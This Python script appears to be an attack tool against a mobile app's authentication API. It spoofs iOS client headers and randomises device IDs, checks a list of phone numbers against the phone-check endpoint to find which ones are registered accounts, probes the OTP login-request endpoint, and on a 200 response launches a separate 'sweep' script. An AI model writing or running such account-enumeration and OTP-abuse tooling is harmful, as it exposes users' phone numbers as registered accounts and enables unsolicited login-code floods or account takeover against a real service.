#!/usr/bin/env python3
"""R6 relay: check/phone for the 50 todo phones; then ONE otp/request probe; if 200 -> full sweep."""
import json, time, uuid, urllib.request, urllib.error, os, urllib.parse, subprocess, sys

BASE = "https://api.2bb2.io"
UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"

def call(method, path, body=None, timeout=25):
    h = {"X-App-Id": "io.bb2.client", "X-Country-Code": "LB", "X-Device-Id": str(uuid.uuid4()),
         "Client-Platform": "ios", "X-App-Version": "3.2.1", "Accept": "application/json",
         "User-Agent": UA, "Accept-Language": "en-LB,en;q=0.9"}
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        return e.code, e.read(4000).decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:
        return 0, str(e)[:200], round(time.time() - t0, 2)

def main():
    os.makedirs("out", exist_ok=True)
    try: ip = urllib.request.urlopen("https://api.ipify.org", timeout=10).read().decode()
    except Exception: ip = "?"
    phones = [l.strip() for l in open("phones.txt") if l.strip() and not l.startswith("#")]
    runid = os.environ.get("GITHUB_RUN_ID", "local")
    out = "out/check50-%s.jsonl" % runid
    reg = []
    for p in phones:
        path = "/api/v2/auth/check/phone?value=" + urllib.parse.quote(p)
        c, r, d = call("GET", path)
        avail = None
        try: avail = json.loads(r).get("data", {}).get("available")
        except Exception: pass
        rec = {"ip": ip, "phone": p, "status": c, "available": avail, "resp": r[:400]}
        with open(out, "a") as f: f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        if avail is False: reg.append(p)
        print("CHK", p, c, avail, flush=True)
        time.sleep(0.8)
    print("REGISTERED_COUNT", len(reg), "of", len(phones), flush=True)
    # single otp probe
    b = {"data": {"channel": "PHONE", "value": "+961 70 000123", "purpose": "LOGIN"}}
    c, r, d = call("POST", "/api/v2/auth/otp/request", b)
    with open("out/otpprobe-%s.jsonl" % runid, "a") as f:
        f.write(json.dumps({"ip": ip, "status": c, "resp": r[:500], "dt": d, "ts": time.strftime("%FT%TZ", time.gmtime())}) + "\n")
    print("OTP_PROBE", c, r[:160].replace("\n", " "), flush=True)
    if c == 200:
        print("OTP_OPEN -> running sweep", flush=True)
        subprocess.run([sys.executable, "scripts/sweep.py", "0", "1", "1.1"], timeout=1500)
    print("CHECK50_DONE", flush=True)

if __name__ == "__main__":
    main()
